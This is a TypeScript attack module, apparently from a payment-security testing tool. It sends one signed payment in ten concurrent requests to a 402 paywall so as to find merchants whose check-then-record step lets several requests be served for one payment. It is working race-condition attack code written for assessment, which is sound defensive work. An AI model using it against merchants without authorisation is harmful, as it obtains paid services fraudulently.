import { defineAttack, outcome, type Evidence } from "../../core/types.js";
import { reasonOf } from "../scheme/reason.js";
import { v1PaymentScheme } from "../scheme/v1-scheme.js";

/** Enough overlap to hit a check-then-record window without hammering the target. */
const CONCURRENCY = 10;
/**
 * A race window is probabilistic: one clean round proves little. Each round uses a fresh
 * payment, and the attack stops at the first round that leaks.
 */
const ROUNDS = 3;
/**
 * A round in which nothing was served says nothing about a race: the payment itself may have been
 * refused for a reason of the moment (a live facilitator rejecting a fresh blockhash, say). Such a
 * round is repeated with a new payment, but only this many times in all, so a target that refuses
 * everything costs a bounded number of payments.
 */
export const MAX_RETRIES = 2;

interface Round {
  readonly round: number;
  /** 1 for the first payment of the round; more when the round had to be repeated. */
  readonly attempt: number;
  readonly reference: string;
  readonly statuses: readonly number[];
  readonly served: number;
  /** Why the target refused, by reason and count; empty when it gave none. */
  readonly reasons: Readonly<Record<string, number>>;
}

function countReasons(reasons: readonly (string | undefined)[]): Record<string, number> {
  const out: Record<string, number> = {};
  for (const r of reasons) if (r !== undefined) out[r] = (out[r] ?? 0) + 1;
  return out;
}

const describeReasons = (r: Round): string => {
  const names = Object.keys(r.reasons);
  return names.length === 0 ? "" : `; reasons given: ${names.map((n) => `"${n}"`).join(", ")}`;
};

/**
 * Says so when a round needed more than one payment. A refused payment may still have settled on
 * the chain, so the verdict must not look like one clean payment per round.
 */
export function describeRetries(rounds: readonly Round[]): string {
  const refused = rounds.filter((r) => r.served === 0);
  if (refused.length === 0) return "";
  const perRound = new Map<number, number>();
  for (const r of refused) perRound.set(r.round, (perRound.get(r.round) ?? 0) + 1);
  const where = [...perRound].map(([n, c]) => `round ${n}: ${c}`).join(", ");
  const why = new Map<string, number>();
  for (const r of refused) for (const [k, c] of Object.entries(r.reasons)) why.set(k, (why.get(k) ?? 0) + c);
  const reasons = why.size === 0 ? "" : `; reasons given: ${[...why.keys()].map((k) => `"${k}"`).join(", ")}`;
  return (
    `; ${refused.length} earlier payment(s) were refused and replaced (${where}${reasons}), ` +
    `so ${rounds.length} payments were signed in all; a refused payment may still have settled on-chain`
  );
}

const asEvidence = (rounds: readonly Round[]): Evidence[] =>
  rounds.map((r) => ({ label: r.attempt === 1 ? `round-${r.round}` : `round-${r.round}-attempt-${r.attempt}`, data: r }));

export default defineAttack({
  id: "merchant-race",
  title: "Concurrent requests with one payment",
  category: "merchant",
  severity: "critical",
  tags: ["merchant", "payment", "race"],
  description:
    `Fires ${CONCURRENCY} requests at once with the same signed payment, up to ${ROUNDS} times ` +
    `with a fresh payment each time (a round in which nothing is served is repeated, at most ${MAX_RETRIES} times in all). A merchant that checks whether a payment is unused and ` +
    "records it in two separate steps serves several of them; an atomic check-and-record " +
    "serves exactly one in every round.",

  async run({ target, signal, log, scheme = v1PaymentScheme }) {
    const rounds: Round[] = [];
    let retries = 0;

    for (let n = 1; n <= ROUNDS; n += 1) {
      for (let attempt = 1; ; attempt += 1) {
        const challenge = await scheme.fetchChallenge(target, signal);
        if (!challenge.requirement) {
          return outcome.inconclusive(
            `resource did not answer 402 with a payment requirement (status ${challenge.status})`,
            [
              ...asEvidence(rounds),
              { label: "challenge", data: { status: challenge.status, body: challenge.body } },
            ],
          );
        }

        const { header, reference } = await scheme.buildValid(challenge.requirement);
        const replies = await Promise.all(
          Array.from({ length: CONCURRENCY }, () => scheme.send(target, header, signal)),
        );
        const statuses = replies.map((r) => r.status);
        const served = statuses.filter((s) => s >= 200 && s < 300).length;
        const round: Round = {
          round: n,
          attempt,
          reference,
          statuses,
          served,
          reasons: countReasons(replies.filter((r) => r.status < 200 || r.status >= 300).map(reasonOf)),
        };
        rounds.push(round);
        log.debug(`race round ${n}/${ROUNDS} attempt ${attempt}: ${served} of ${CONCURRENCY} served`);

        if (served > 1) {
          return outcome.vulnerable(
            `round ${n}: ${served} of ${CONCURRENCY} concurrent requests with one payment were served`,
            asEvidence(rounds),
          );
        }
        if (served === 1) break;
        if (retries >= MAX_RETRIES) {
          return outcome.inconclusive(
            `round ${n}: the payment was never accepted (statuses: ${[...new Set(statuses)].join(", ")}` +
              `${describeReasons(round)}), even after ${retries} new payment(s); the race cannot be judged`,
            asEvidence(rounds),
          );
        }
        retries += 1;
        log.debug(`nothing served: repeating round ${n} with a new payment (${retries}/${MAX_RETRIES})`);
      }
    }

    return outcome.resilient(
      `exactly 1 of ${CONCURRENCY} concurrent requests was served in each of ${ROUNDS} rounds` +
        describeRetries(rounds),
      asEvidence(rounds),
    );
  },
});
